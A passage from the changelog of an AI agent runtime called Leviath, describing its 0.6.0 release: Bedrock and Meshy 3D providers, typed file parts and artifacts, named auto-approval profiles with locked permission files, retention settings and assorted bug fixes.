  field (OpenRouter), an account setting Leviath reads and writes (Bedrock,
  `GET`/`PUT /data-retention`), or an agreement no API can read (OpenAI,
  Anthropic, Google), with the models that retain regardless (Claude Fable 5
  and Mythos 5) called out. `[providers] zero_retention = true` (or
  `lev providers retention set zero`) sends OpenAI `store = false`, routes
  OpenRouter only to zero-retention endpoints, sets Bedrock's account mode to
  `none`, and refuses at spawn a stage whose model still keeps something.
  `zero_retention_agreements` declares the contracts you hold; `retention` on
  a `[model_capabilities]` or `[model_providers]` entry answers for one model
  or one custom host; `lev models show` prints a model's own answer.

## 0.6.0 - 2026-09-14

### Added

- AWS Bedrock is a built-in provider. Set `AWS_BEARER_TOKEN_BEDROCK` (a
  Bedrock API key, not an AWS access key) or choose it in `lev setup`
  (`--bedrock-key`, `--bedrock-region`, and a region picker on the Defaults
  screen), and name models by their inference-profile id:
  `bedrock/us.anthropic.claude-sonnet-5`. Requests go over Converse and
  ConverseStream, so streaming, tools, images and PDFs work; Claude's
  extended thinking and Nova 2's reasoning pass through a stage's parameters,
  and a Claude's signed reasoning is replayed on the next turn. Token counts
  are exact where Bedrock counts them (its CountTokens, or Anthropic's route
  on `bedrock-mantle` for the newest Claude). Each model's context window and
  output cap come from AWS's model cards, kept current by the new
  `cargo xtask bedrock-windows` and its weekly workflow, and prices from
  AWS's public price list at start-up, with the Marketplace-billed Claude
  models priced from Anthropic's rates. The region follows `AWS_REGION`, then
  `AWS_DEFAULT_REGION`, then `us-east-1`; `bedrock_base_url` points inference
  at a gateway. `GET /api/config` reports `has_bedrock_key` and
  `bedrock_region`, and `PUT /api/config` takes `bedrock_key` and
  `bedrock_region`. (#844)

- Rhai tools can fetch a file: `http_get_bytes(url [, headers])` returns the
  declared `mime_type` and the raw `bytes`, ready for `write_part`, under the
  same permission as `http_get`. The bundled `web_fetch` uses it: a URL that
  answers with an image, a sound or a PDF is stored as a part of the run and
  attached to the tool result instead of coming back as a refusal, so a model
  that takes the type sees the file. (researcher, deep-researcher,
  wide-researcher and data-analyst bumped.) (#842)

- The Gemini provider's offline listing (what `lev models list` and the
  picker show before a live listing is read) names the 2.5 models, including
  `gemini-2.5-flash-image`, beside the 3.x ones. (#842)

- A fan-out worker's files travel up with its answer. Each artifact a worker
  hands back is stored again under the parent's run and rides on the merge
  report's entry as a part named `<item>/<artifact>`, so a merge stage whose
  model takes images or meshes sees the files themselves rather than each
  worker's description of them. A file the store lost or one over the part
  ceiling is left out with a warning. (#841)

- `AgentWorld::artifact_bytes` reads one of a run's artifacts back from its
  blob store, so an embedder that has the name, type and hash from `result`
  no longer needs to know where the world keeps its files. (#841)

- The Meshy provider lists its six operations, so a configured key shows them
  on `GET /api/models` and `lev models list` like any other provider's models. (#841)

- `GET /api/agents/{id}/artifacts/{name}` serves one file a run handed back,
  by the name its answer lists, from the blob store by hash first and the
  working directory second (capability `runs.artifacts`). A client had the
  name, type and hash from the result and no route that took any of them: a
  file a model made and nothing wrote to disk was unreachable over HTTP.
  `files/raw?path=` now falls back to the same store for a path the answer
  lists as an artifact, and an Agent Client Protocol host's `resource_link`
  points at the stored file when the working directory has no copy. (#841)

- A sub-agent's files reach its parent. `wait_for_agent` and `check_agent`
  list the child's artifacts under its answer and hand them up as parts of
  the tool result, stored again under the parent's run and named
  `<child>/<artifact>`, so a parent whose model takes the type sees the
  file itself. (#841)

- A new lint, `output-stage-cannot-answer`: an output stage whose models
  cannot call tools (an image model, a 3D generator) can never reach
  `submit_output`, so unless it declares an artifact and routes the produced
  part the run ends with nothing after re-submitting the job up to six times.
  Said at validate time, as an error. (#841)

- A transition gate can require a count: `require_region_entries = { region =
  "views", at_least = 4 }` holds the stage and re-runs it with the gate's
  message until the region holds that many entries. It is what lets a stage
  whose model cannot call tools - an image model, which returns however many
  pictures it likes per reply - draw until its set is complete, and it makes
  "build from four views" a rule the runtime keeps rather than a wish in a
  prompt. The bundled `sprite-to-3d` uses it on its drawing stage and on the
  edge into the build. (#840)

- An output stage whose model makes a file - a 3D generator, an image model -
  can hand that file back as the run's answer with no `submit_output` call and
  no text turn. Route the produced part into a region with `output_routing` and
  declare it under `[[stages.<name>.output.artifacts]]`; when the routed parts
  satisfy the declared artifacts, the run records them as its final output
  directly. Only the stage's own `output_routing` targets are searched, so an
  input part in another region is never mistaken for a produced one, and a stage
  whose model returned only text still falls back to the `submit_output` nudge.
  This lets a pure "bytes in, bytes out" pipeline run with no text provider at
  all: the bundled `image-to-model` and `model-to-animated-model` are now single
  Meshy stages that need only `MESHY_API_KEY`, and `text-to-image-to-model` no
  longer needs a text model for its final step. (#836)

- The Meshy provider gains three more operations: `text-to-3d` (a text prompt to
  a textured mesh, a preview task then a refine task), `retexture` (a mesh plus a
  text style to a re-textured mesh), and `animate` (a mesh to an animated mesh -
  it rigs the model, looks the requested action up in Meshy's animation library,
  and applies it). Each runs its phases under one `request_timeout_secs`, and its
  text prompt or action comes from a visible region's text. (#833)

- Meshy is a first-class provider for generative 3D. A stage selects it with
  `provider = "meshy"` and one of `image-to-3d`, `multi-image-to-3d` or `rig`:
  the stage's visible image or mesh parts go in, and it submits a Meshy REST
  job, polls it to completion under the stage's `request_timeout_secs`, and
  hands back the produced `.glb` (and, for a generation, its preview render) as
  a stored part the run stores and routes like any other. `MESHY_API_KEY` is now
  a provider credential (`[providers] meshy_api_key`, a `MESHY_API_KEY` env
  fallback, and a `lev setup` entry) rather than a bundled agent's MCP secret.
  A reply whose whole output is a produced part now ends its stage instead of
  being nudged to call a tool it does not have. (#832)

- Blueprints can declare what has to be in place before they run, as a top-level
  `[[dependencies]]` array: an MCP server with the env secrets it needs, an
  environment variable, a program on `PATH`, or a condition a Rhai script
  decides. An unmet required dependency fails the spawn before any model is
  billed. `lev deps list` shows what an agent needs, `lev deps check` says
  whether this machine has it and exits non-zero when it does not, and
  `lev deps install` sets it up after asking: it writes an MCP server's
  non-secret settings into your config and allowlists the secret it needs, so a
  `${VAR}` in the server's headers or a stdio server's env is filled from your
  environment at connect time rather than written to a file; or it runs a
  declared shell command or Rhai install script.
  `lev validate` lists each declared dependency and whether this machine has it,
  and `GET /api/blueprints/{name}` carries them as `dependencies` (announced by
  the `blueprints.dependencies` capability). A bundled `sprite-to-3d` agent
  turns a sprite sheet into a rigged, game-ready model with Meshy and declares
  the Meshy dependency (#827).

### Fixed

- The bundled reviewer's parallel review never ran: a fan-out worker is
  spawned with its work item as its task, and the reviewer declared no region
  to hold one, so every `review_worker` was refused at spawn and the deep
  review quietly covered for all of them. The reviewer (0.2.7) now has a
  `task` region, `lev validate` reports the shape as
  `fanout-worker-task-unheld` for any blueprint that repeats it, and a worker
  of its own blueprint is no longer asked for the caller inputs the parent
  was started with (the reviewer's required `--diff`), since its share of
  them travels in the work item. `lev run reviewer --diff @x.patch` still
  needs no task: a blueprint whose task region is optional is not asked for
  one when a region or an attachment was handed in.
- `web_fetch` failed on nearly every non-text file it was handed (an image, a
  PDF) with "Size of array/BLOB too large": the script engine's array ceiling
  of ten thousand elements applies to blobs too, so the bytes `http_get_bytes`
  fetched never reached the script. The ceiling is now the same 32 MiB the
  host caps a fetched body at.
- A PDF was billed half a token per byte, so a 2 MB brochure counted as over
  a million tokens and a stage that handed it to a model that reads PDFs died
  on the context limit. A document is now billed by its pages, with the new
  `per_page` token rule (`{ per_page = 2000 }` for `application/pdf`; also
  `lev mime add --tokens per_page=N` and `PUT /api/mime`): the page count is
  read off the file, a stand-in says `12 pages`, and a file whose pages cannot
  be counted is taken as a page per 64 KiB.
- A sprite-to-3d run whose mesh Meshy refused to rig ("Pose estimation
  failed": a waving arm, a prop merged into the body, a non-humanoid shape)
  ended with an error and no output after the build had succeeded. The
  bundled agent (0.3.2) now finalizes the unrigged model with the refusal on
  record, and the Meshy provider's error says what the refusal means and what
  usually fixes it (an upright A-pose character with limbs apart, built from
  several views) instead of reading as a malformed request.
- A run title that came back as a markdown heading kept its `#`; the marker is
  stripped like the quotes around a title are.
- `lev run --help` said the bundled coder's plan approval holds an unattended
  run for a person; it resolves as approved, and the help now says so.

- A produced part the run could not keep (over `[mime] max_part_bytes`, or a
  world with no store) vanished into a line in the reply and nothing else; the
  stage log and the daemon log now say what was dropped and why, so a stage
  left with nothing to hand back reads as a ceiling rather than a model that
  made nothing. (#841)

- `mime-unseen` fired on every stage of a media pipeline, since a drawing
  stage cannot see the mesh region and the build stage cannot see the images:
  that is the runtime handing each model its stand-ins, as designed. It is
  now information when a stage's models see some of what it takes, and a
  warning only when they see none of it. (#841)

- `unbounded-percentage-budget` measured every percentage region against the
  Meshy provider's 64-million-token "window", which is the ceiling its REST
  call takes a mesh under, not a context window. A model that does not write
  text no longer counts toward the widest declared window. (#841)

- `lev blobs` and `GET /api/agents/{id}/blobs` reported a stored part's
  native token estimate (2.4 million for a 9 MB mesh) as its `tokens`; the
  figure is now what the region charges it, its stand-in. (#841)

- The title call no longer tries a model that does not write text. A run whose
  entry stage is a Meshy operation or an image model put that model at the
  head of the title chain and spent a failover step (for Meshy, a real job
  submission) learning it cannot write a sentence. (#841)

- A stage whose name carries a hyphen could never be chosen by the router: the
  routing reply was split on every non-word character, so `generate-more`
  became `generate` and `more`, matched no edge, and the run advanced along
  the first edge declared instead - silently, and on every decision. A hyphen
  now stays part of the word, the way an underscore always did. (#840)

- A stage that showed a model pictures starved every stage after it of output.
  The window's prompt calibration compared the provider's bill with the
  window's estimate, but the window charges a stored part its one-line
  stand-in while a model that takes the bytes is billed the image's real cost;
  the gap was learned as a permanent "shortfall", and a later text-only stage
  was then budgeted as if its prompt filled the window - replies capped near
  zero, a `submit_output` cut off mid-argument three times, the run failed. The
  cost of the parts a request sends as bytes is now known at dispatch and comes
  off the bill before the comparison. (#839)

- The parts a reply produced landed in their routed region as one entry, so a
  stage that had to drop one bad render among nine could only drop all nine -
  and kept a stock photo in the set a mesh was built from rather than do that.
  Each routed part is now its own entry, keyed by the part's name, so
  `context_delete` and `context_read` can name it the way `context_list` shows
  it. (#839)

- `context_read` with a `key` on any region other than a hashmap returned the
  whole region; it now returns the named entry, or `[not found]`, and takes an
  `index` for an unkeyed entry the way `context_delete` does. (#839)

- The bundled `sprite-to-3d` reference stages judge likeness, not just parts. A
  render could carry every accessory and still be the wrong character: the prep
  stage now checks its anchor view against the art for face, expression,
  proportions and outfit before drawing the views that must match it; the
  critique stage logs a wrong likeness or a changed garment as a serious item;
  assess-coverage builds only from four usable views (the builder symmetrises
  what it cannot see) and cannot leave without writing the build hints; long
  hair, tails and capes are drawn clear of the body so the builder does not
  fuse them to it; and the verify stage rejects a model missing a one-sided
  signature part the source shows. (#840)

- The bundled `sprite-to-3d` filter stage is told what the builder actually
  uses - the first four images in its region, in listing order - and keeps at
  most four, with the iteration room to prune a busy pass one render at a
  time. A model the verify stage rejects goes back through the reference loop
  (draw, filter, critique) rather than straight to a rebuild: the builder only
  sees the reference views, so a rebuild from the same four with the same
  settings returned the same model, twice, at ultra-mode cost. (#839)

- A run could not be started with an attachment over about 6 MB: the daemon's
  control socket capped a request at 8 MiB, a spawn carries its attached files
  as base64 on that one request, and a 7 MB mesh - an ordinary Meshy output -
  was cut mid-line and refused as `invalid request: EOF while parsing a string`,
  from `lev run --attach` and from the API's multipart upload alike (which had
  accepted the file). The cap is now 64 MiB, enough for a file at the
  `[mime] max_part_bytes` ceiling, and a request that still exceeds it is
  refused with a message that names the limit. (#837)

- A Meshy stage whose prompt or animation action lived in a pinned region (the
  `task` region a caller fills) never saw it: the operations read only message
  text, and a pinned region renders into the system prompt. So the bundled
  `model-to-animated-model` applied its default walk whatever action the task
  named, and a `text-to-3d` or `retexture` fed from a pinned region refused for
  want of a prompt. With no message text the operations now read the stage's
  pinned regions (never the runtime's own instruction block), and `animate`
  takes an `action` parameter beside `texture_prompt` for a stage that wants to
  pin the clip. (#837)

### Changed

- The default ceiling on stored media carried in one model request is now 20 MiB
  rather than 64 MiB. Several vendors reject a request whose image content
  exceeds about 30 MB, and 64 MiB sat above that, so a request heavy with images
  hit the vendor's hard error instead of the runtime's own backstop; at 20 MiB
  the oldest media becomes stand-ins before the vendor limit is reached. Raise it
  in `[mime]` for a provider that allows more (#400).
- A stage that produces an image now notices when the model replies with text
  and no image, which usually means the image generation failed or was refused.
  It sends the model's own words back so the retry is informed, and after a few
  such replies it lets the stage end rather than looping. The reply's text
  often carries the reason, so it is no longer lost (#400).
- An image a model draws is now named after its own content,
  `image-<sha>.png`, rather than its position in the reply. Two images drawn in
  different turns no longer collide on `image-1.png`, so a later stage can point
  at one exactly to keep it or drop it, and byte-identical images share the one
  name the run's blob store already dedupes them to (#400).
- The bundled `sprite-to-3d` agent now draws a front T-pose and matching back
  and side views, keeps the best of each and drops the rest, builds one model
  from all the views with Meshy (symmetry off, so an arm cannon survives), and
  checks the result against the views before finishing, rebuilding a bounded
  number of times if it drifted (#400).
- The dashboard stage graph reads more clearly. A stage that can end the run
  shows a `⏹` in its box's top-right corner instead of a `can end` badge on the
  crowded detail row; the row now names what the stage takes and hands back as
  `in text · <types> · out text · <types>`, with text always shown; and a box
  grows to fit its own in/out on a left-to-right graph, so a stage with several
  types is wider without widening every other box (top-to-bottom and wrapped
  graphs keep a uniform width) (#400).
- `--yolo` takes an optional profile, `--yolo=<name>`, on `lev run` and
  `lev agent-client`. The equals sign is required, so `lev run --yolo coder`
  keeps meaning "run coder, plain yolo". The bare flag is unchanged.
- `default_model` is two settings now, named for what they do. `override_model`
  is what `default_model` was: while set, every stage that allows a user
  default starts on it, ahead of the models its blueprint names. `fallback_model`
  is new and is what the old name promised: tried after every model a stage
  names and before `[providers] fallback_order`, so it carries a stage none
  of whose own models is configured here and never moves a stage off a model
  its blueprint chose. Unset is the valid default for both. A config written
  before this loads its `default_model` as `fallback_model`, which is a change
  of behaviour for that install: stages go back to their blueprint models. The
  load says so, `lev doctor` warns, and `lev update` rewrites the key with the
  user watching; setting `override_model` restores the old behaviour (#795).
- A run says when one of those settings moved a stage off the model its
  blueprint named: one `[model] stage 'fix' starts on openrouter/deepseek-v4-flash
  (override_model); blueprint asked for openrouter/deepseek-v4-pro` line per
  stage in the run's log at spawn, so it reaches `lev run` output, the
  dashboard and the journal. A stage that starts on its own first choice says
  nothing. `lev validate` prints `override_model` and `fallback_model` beside
  `default_provider`.
- `GET /api/config` reports `override_model` and `fallback_model` in place of
  `default_model`, both always present and `null` when unset; `PUT
  /api/config` takes both with the same three states (absent, `null`, a
  string) and the same empty-string refusal. `default_model` is gone from the
  API. `lev setup --default-model` is `--override-model`, with
  `--fallback-model` beside it. In the wizard both settings sit on the
  advanced tuning screen, as Override model and Fallback model, so the main
  screen asks only for providers and their order. The embedding builder's `default_model(provider, model)` is
  `override_model(provider, model)`, `default_provider(provider)` sets the
  provider alone, `fallback_model(model)` is the new setting, and the old
  `fallback_model(provider, model)` that appended to the failover chain is
  `fallback_route(provider, model)`.

### Added

- A stage can route the parts a model produces to regions of their own, by mime
  type. `[stages.<name>.output_routing]` maps a mime pattern to a region
  (`"image/*" = "artwork"`); a reply that mixes text and other parts is split
  part by part, each part going to the most specific matching pattern's region,
  and the text and any unmatched part staying in `conversation`. The point is to
  hand a produced file (a picture from an image model, a document a generator
  returns) to a later stage or the user instead of leaving it in the transcript,
  so unlike `tool_routing` the target need only be a region the blueprint
  declares. It is mime types throughout, so the same table routes audio, video
  or any registered type (#400).
- A stage can empty regions when it is entered, for a clean slate.
  `[stages.<name>.context] reset = ["conversation"]` clears the named regions on
  entry (the content is gone, not merely hidden), so a stage starts with only
  what its visible regions hold. Unlike `hide`, `reset` may name `conversation`
  (#400).
- `submit_output` can name a file the run produced but never wrote to disk (a
  picture from an image model, which lives in the run's store) as an artifact.
  When the path is not a workdir file, the name, then a sha256 prefix, is
  resolved against the run's produced parts, and a match is written to that path
  before it is recorded, so the user and any later stage get a real file (#400).
- A run's file listing types each entry. `GET /api/agents/{id}/files` entries
  carry a `mime_type`, resolved by the run's registry from the file's name, so
  a console can decide whether to render a file, or offer it to a region that
  `accepts` a type, without a request per row or a guess of its own. Typed by
  extension only (not sniffed) and empty for a directory; `.../files/raw` still
  sniffs the bytes when an exact answer is needed. Announced as
  `runs.files.mime_type` (#812).
- Named yolo profiles. `lev run --yolo=<name>` runs under a profile from
  `yolo.toml` beside `config.toml`, which says which tool calls run unprompted,
  which still go through the ordinary approval prompt, and which are refused,
  per tool (names, globs, `@groups`) and per shell command (word globs, with
  `args` scoped to paths that resolve inside a tree), and whether the model's
  questions, the stage checkpoints and the taint gate still reach a person. A
  profile never lifts a configured deny. The file is read at spawn and when a
  run resumes, so edits need no daemon restart; a child, a fan-out worker and a
  restarted run inherit the name. `lev yolo list|show|test|init` reads and
  tries the file, and `GET /api/yolo`, `GET /api/yolo/{name}`,
  `POST /api/yolo/test` and the admin-only `PUT /api/yolo` do the same over
  HTTP. `POST /api/agents` takes `yolo_profile`, which `--no-remote-yolo`
  refuses with `yolo`.
- `[security] lock_permission_files`, on by default: a run's `write_file`,
  `edit_file` and `shell` calls that name `config.toml`, `yolo.toml`, the taint
  policy and its rules, or the `providers/` and `tools/` script directories are
  refused before any policy is consulted, `--yolo` or not, and a seed at spawn
  is held to the same rule. An agent could otherwise widen what its next spawn
  is allowed to do from inside a run.
- Typed mime parts. A region entry, a tool result, a user message, a model
  reply and a final output are each a list of parts, and a part is one piece
  of content with a mime type: a paragraph, a PNG, a WAV clip, an MP4, a PDF,
  an OBJ model. Text is a part like any other; its bytes travel inside the
  entry, while any other part is stored once under `<run>/blobs/<sha256>` and
  referenced by hash everywhere else, so the journal and `context.json` never
  grow by a file's size. What a type *is* comes from a mime registry rather
  than from code: the compiled defaults, then `[mime_types]` in the config,
  each row naming a family, whether the bytes are text, a token rule,
  extensions, a magic prefix and a stand-in template, and `[mime]` sets the
  size ceilings. `lev doctor` reports a row that will not load. A region says
  what it takes with `accepts = ["text/*", "image/png"]` and is bounded by its
  token budget; a region with a `schema` takes text only. A snapshot or journal
  written before this reads back unchanged, since a plain string is still how a
  text-only entry is written (#400).
- Every model says what it takes and what it can hand back, as mime type
  patterns. The built-in tables know that Claude reads images and PDFs, that
  Gemini also takes audio and video, which OpenAI models see, hear or draw,
  and which Ollama builds are vision models; OpenRouter's listing corrects
  that from its `architecture` block and Ollama's `/api/show` from its
  `capabilities`; `[model_capabilities.<id>] input_types / output_types`
  correct both, and a Rhai provider declares `// @input_types` and
  `// @output_types`. For the vendors whose APIs report nothing per model,
  the precise lists live in a compiled table refreshed from OpenRouter's
  catalogue by `cargo xtask modalities`, as `cargo xtask prices` refreshes
  list prices, so a model that takes images but not PDFs is described as
  such rather than by a whole-vendor guess. `lev models` shows a `MIME`
  column and takes `--accepts image/png`, `lev models show` prints both
  lists, and `GET /api/models` carries `input_types` and `output_types`
  (#400).
- A stored part reaches the model. Assembly emits a mime block per stored
  part beside a one-line stand-in that names it, and the inference lane
  fills the bytes in right before the request goes out: as the vendor's own
  image, audio or document block when the model's input types cover the
  part, as text when the registry says the bytes are text (a `model/obj`
  file goes to any text model as text), and as the stand-in alone
  otherwise. A region that renders into the system prompt has its stored
  parts lifted into one leading user message, so the prefix still caches.
  Anthropic gets `image` and `document` blocks, the OpenAI-shaped providers
  `image_url`, `input_audio` and `file` parts, Codex `input_image` and
  `input_file`, and a Rhai provider the neutral `mime` block with the
  base64 in `data`; the Claude Code transport and every lane that does not
  hydrate send the stand-in. The journal and `context.json` never hold
  base64. `[mime] max_media_bytes_per_request` caps the bytes of stored media
  one request carries, oldest sent as stand-ins first, a backstop for the
  vendor request-size limits a token budget cannot see (#400).
- Stages declare typed inputs and outputs. `[stages.<name>.input] accepts`
  states what a stage takes as parts (else the union of its visible regions'
  `accepts`), and `as_text` names types whose parts reach the model as text
  whatever it takes; a stage listing several models is resolved onto the one
  that can see what it takes. `[[stages.<name>.output.artifacts]]` declares
  the files a stage hands back by `name`, `type`, `required` and
  `description`, and `submit_output` takes each as a path or as
  `{ name, path, type }`: every file must exist inside the working
  directory, a required one that is missing or a declared one of the wrong
  type is refused back to the model, and each accepted file is typed,
  hashed, stored as a part of the run and mirrored into `final_output`.
  `artifacts` on the answer, in `meta.json`, on `GET /api/agents/{id}/result`
  and on the completion webhook is now a list of `{ name, path, mime_type,
  size, sha256 }` rather than paths; an answer recorded before this reads
  back with each path's file name and an unknown type. `lev result` lists
  them with their types and hashes, `lev validate` prints what each stage
  takes and hands back and warns `mime-unseen` when a stage's models cannot
  see a type its regions take (#400).
- Rhai scripts handle parts. A script tool reads a stored part's bytes with
  `read_part(name)` (by file name or hash prefix), stores new bytes with
  `write_part(bytes [, type [, name]])`, sees what the run holds with
  `list_parts()` and `find_part(name)`, and returns `#{ content, parts }`
  to hand parts back on its result; `// @accepts` and `// @produces`
  declare the types it takes and makes, which `lev tools` shows. The parts
  a tool can name are the ones in the agent's context when the batch was
  dispatched plus what the batch wrote. A custom region's `entries[i]`
  carries `parts`, and a stage hook's `ctx.parts` lists each region's
  stored parts (#400).
- A tool result is text plus any stored parts the tool produced, all the
  way through: the tool lane, the routed region entry, the journal's
  `ToolCallDone` record (a plain string when it is text alone, so every
  journal written before this reads back unchanged) and the crash-resume
  replay. `read_file` on a file that is not text stores it as a typed part
  rather than failing, an MCP server's `image`, `audio` and blob-carrying
  `resource` blocks are decoded and stored beside its text, and a
  `resource_link` is described with its URI and type. Two context tools
  move bytes the other way: `context_attach` puts a workdir file into a
  region as a part, with a caption and a key so a newer version replaces
  the older, and `context_export` writes a stored part back into the
  workdir by file name or hash prefix (#400).
- Files reach a run over HTTP. `POST /api/agents` and `POST
  /api/agents/{id}/message` take `multipart/form-data` (a `request` field
  of JSON plus file fields named `part` or `part:<region>`), a JSON `parts`
  list naming files inside the run's working directory, and `@path` tokens
  in the task, a region's text or a message, resolved inside the working
  directory. `GET /api/agents/{id}/blobs` lists the stored parts a run
  holds and `/blobs/{sha256}` serves one under its own content type, `GET
  /api/agents/{id}/files/raw?path=` serves a workdir file the same way, and
  `GET /api/mime` lists the effective mime registry. Both byte routes
  advertise `Accept-Ranges: bytes` and answer a single `Range` request with
  `206 Partial Content` and a `Content-Range`, so a client can scrub or
  resume. `[serve] max_upload_bytes` (32 MiB by default) bounds a request
  body and is reported under `limits`. Announced as `spawn.parts`, `messages.parts`,
  `runs.blobs`, `runs.files.raw`, `runs.result.artifacts` and
  `mime.registry` (#400).
- The mime registry can be written over HTTP, not only read. `PUT /api/mime`
  adds a row to `mime_types.toml` beside the config, or sets the fields sent
  on the one already there, and `DELETE /api/mime?mime_type=` takes one out -
  the same file and the same validation `lev mime add` and `lev mime remove`
  use, so a console can create the custom type a region, a stage input or a
  declared artifact names without handing the operator a block of TOML to
  paste. Both need `--allow-admin` and are announced as `mime.write` (#814).
- Files reach a run from the command line. `lev run --attach
  path[:region][:type][:text]` puts a file in a region as a typed part, a
  `--<region> @file` whose bytes are not text attaches instead of seeding,
  and a `@path` inside the task or a region's text attaches that file to
  the same entry while the text keeps the name. `lev msg --attach` and a
  `@path` in a message do the same for a running agent, with the files
  landing beside the words as one entry. The control socket's spawn and
  message requests carry `parts` (base64 on the wire), the daemon stores
  each one under the run's `blobs/` and writes the reference into the
  region, and a region that refuses the part's type or is over `[mime]
  max_part_bytes` refuses the spawn by name, or drops the part from a
  message and keeps the text (#400).
- Files come back out from the command line. `lev result --artifact <name>`
  streams one produced file to stdout, `--out <dir>` writes every produced
  file (or the named one) into a directory, and `--open <name>` hands one
  to the operating system; the bytes come from the run's store when the
  answer recorded a hash, else from the working directory. `lev blobs
  <run>` lists every stored part a run holds with its type, size, shape,
  tokens, hash and regions, and `lev blobs <run> <name-or-hash>` fetches
  one to stdout, `--out` a path, or `--open`. `lev mime list` prints the
  effective mime registry with each row's source and `lev mime check
  <file>` says what a file resolves to and how a model would see it. `lev
  context --full` shows each stored part as its own row (#400).
- A text answer to a question carries files. `lev respond --attach` and a
  `@path` in the answer, a `@path` in a reply typed on the dashboard, and
  `parts` or a multipart upload on `POST /api/agents/{id}/interaction` all
  put typed parts on the answer; the run stores them and writes them beside
  the words in the tool result, so the model reads the file where the
  answer mentions it. A choice or an approval refuses files. The dashboard
  shows an unfolded entry's stored parts as rows of their own in the
  Context view, opens one with the operating system on `v` and writes it
  into the run's working directory on `w`, lists the files a run produced
  under its answer in the Final view, and attaches the files a task names
  with `@path` when a run starts from the new-run screen, counting them on
  the task box as you type. The new-run screen's Inputs pane gives a file
  region a picker of the working directory, filtered to the types the region
  accepts, so a file reaches a region by being chosen rather than named and
  never with an `@`; a region takes as many files as its token budget allows,
  added and removed in the picker. How many that is comes from the budget, not a
  fixed count: the row and the picker name the budget (`≤117k tok`, the region's
  share of the entry model's context window), each candidate shows its own token
  cost, and a file that would overflow the budget is refused with the reason.
  The run is stopped with a named error rather than started with a region that
  cannot hold what it was given (#400).
- The stage graph shows the mime a stage takes beyond text (`◧ image/*
  audio/wav`, from its regions' `accepts` or its `[input] accepts`) and the
  files it declares it hands back (`▤ video/mp4`), in the explorer, the
  new-run preview, the agent editor and `lev validate --graph` alike. A path
  whose file the next stage's regions cannot take carries `!` on its label,
  and the explorer's caption names the type that would cross as a stand-in
  (#400).
- The operator's mime rows live in `mime_types.toml` beside `config.toml`,
  the way yolo profiles live in `yolo.toml`: a key per type with the same
  fields as before, layered over the compiled defaults and over a
  `[mime_types]` table in the config, which still loads. `lev mime init`
  writes a commented example, `lev mime list` names the file as a row's
  source, `lev doctor` names it when it will not load, and
  `lock_permission_files` keeps a run's tools out of it. An edit reaches
  the next run without a restart (#400).
- Every run types its bytes by its own copy of the mime registry: the
  operator's rows with the blueprint's own `[mime_types]` layered on top,
  built at spawn and read by the tools, the request builder and the message
  path alike. A blueprint's rows reach that agent's runs only, are checked
  when the manifest is parsed (a misspelled field fails `lev validate` and
  the spawn), and travel with the agent (#400).
- An edit to `mime_types.toml` or to `[mime_types]` in the config reaches
  runs already under way, not only the next one. The daemon re-reads both on
  its own timer, every thirty seconds, and rebuilds every live run's registry
  over the new rows; a new run reads them as it spawns (#400).
- A mime row may name a `check`: a Rhai script beside the file that names
  it whose `check(bytes, mime_type)` refuses bytes that are not what they
  claim. It runs once, where bytes are stored, so an upload, a tool result, a
  `read_file`, a model's reply and a `submit_output` artifact are all refused
  with the reason when they fail it; a check that cannot run refuses too. The
  operator's checks are compiled when the registry is built and reported by
  `lev doctor` when they will not load; a blueprint's at spawn, fenced to the
  blueprint's directory like its other scripts. Nothing checks the bytes of a
  type whose row names no check, as before (#400).
- `lev mime add <type>` writes a row into `mime_types.toml` from flags
  (`--family`, `--text`, `--tokens`, `--extensions`, `--magic`, `--stand-in`,
  `--check`) and sets the fields given on a row that is there; `lev mime
  remove <type>` takes one out; `lev mime show <type>` prints one type as
  the registry resolves it. The file is checked before it is written. `lev
  mime list` gains a check column and `lev mime check <file>` runs the
  type's check over the file and prints the verdict. `lev mime init` says
  in its help that it is optional (#400).
- `mime_check` is a sixth `kind` on the scripts routes (`GET /api/scripts`,
  `GET/PUT/DELETE /api/scripts/mime_check/{name}`, `POST
  /api/scripts/validate`): the operator's checks are listed and addressed
  relative to the config's directory, a blueprint's beside the agent with
  `?agent=`. `scripts.mime_checks` in `capabilities` says so. `lev validate`
  prints the rows a blueprint adds, the dashboard's type chooser offers them,
  and a new `mime-type-overrides-builtin` lint warns when a blueprint row
  changes the family or the text flag of a built-in type (#400).
- `[stages.<name>.tool_accepts]`: what each tool may be handed at a stage,
  as `tool = ["image/*"]`. A stored part outside the list is out of that
  tool's reach there: `spawn_agent`'s `parts` refuses it by name, a script's
  `list_parts` leaves it out and its `read_part` names the limit, and
  `context_export` refuses it the same way. Inline text is never hidden.
  `lev validate` prints each stage's limits and warns
  (`tool-accepts-ungranted`) about a limit on a tool the stage does not
  grant (#400).
- The dashboard's new-run screen has an Inputs box: one slot per region the
  blueprint takes from the caller beyond the task. A file typed there is
  attached to that region as a typed part, the way `lev run --pictures
  @photo.png` is, and text seeds it, so a picture no longer has to ride in
  the task region to reach an agent from the dashboard. `Tab` from the
  agent list stops there when the agent has such regions (#400).
- The dashboard's agent editor is laid out around what moves through a
  stage. Its tabs are *Behaviour*, *Inputs & outputs* (the regions the
  stage reads and what each takes, what it takes beyond them and reads as
  text, the answer's format, the files it hands back), *Models & tools*
  (the chain, the tools, and what each tool may be handed at the stage)
  and *Context & tools*. A region, a declared file and a loop's path open
  in a window over the editor instead of replacing the inspector, and every
  mime type field is one chooser of the families, every type the registry
  knows and a typed `type/subtype`. The keys round-trip the way the
  runtime reads them, and the graph beside the inspector wears the badges
  as you edit (#400).
- `lev agent-client` advertises `image` and `audio` prompt capabilities. An
  image or audio block's bytes, and a `resource` block's `blob`, become
  parts on the task region (or on the message, on a later prompt), a prompt
  that is only files gets a line naming them, and a `resource_link` is
  named in the text: one whose `file://` URI points inside the session's
  working directory is read there and rides along as a part, marked as
  attached, and any other is marked as not fetched. The files a run produced
  follow its answer as `resource_link` blocks with a `file://` URI into the
  session's working directory. Embedders get the same: `SpawnSpec::attach`,
  `AgentWorld::send_message_with`, `InteractionResponse::with_parts`, and
  `artifacts` on the answer (#400).
- Mime a model produces comes back as parts. An OpenAI-shaped provider
  reads data URIs off the reply (OpenRouter's `images` list, `image_url`
  items in a content array, streamed or not) and a Rhai provider returns
  them under `parts`; the runtime stores each one and writes it beside the
  reply's text on the assistant turn, named as the provider named it, so
  the next request, `lev blobs`, the dashboard and the API all see it. What
  the run cannot keep is described in the reply instead. `perf-tools/mock.py`
  draws a PNG with `LV_MOCK_IMAGE=1` (#400).
- `spawn_agent` takes `parts`: stored parts of the parent run, by name or
  sha256 prefix, read from the parent's store and put on the child's task
  region as typed parts, delivered as the parent's were. A name that matches
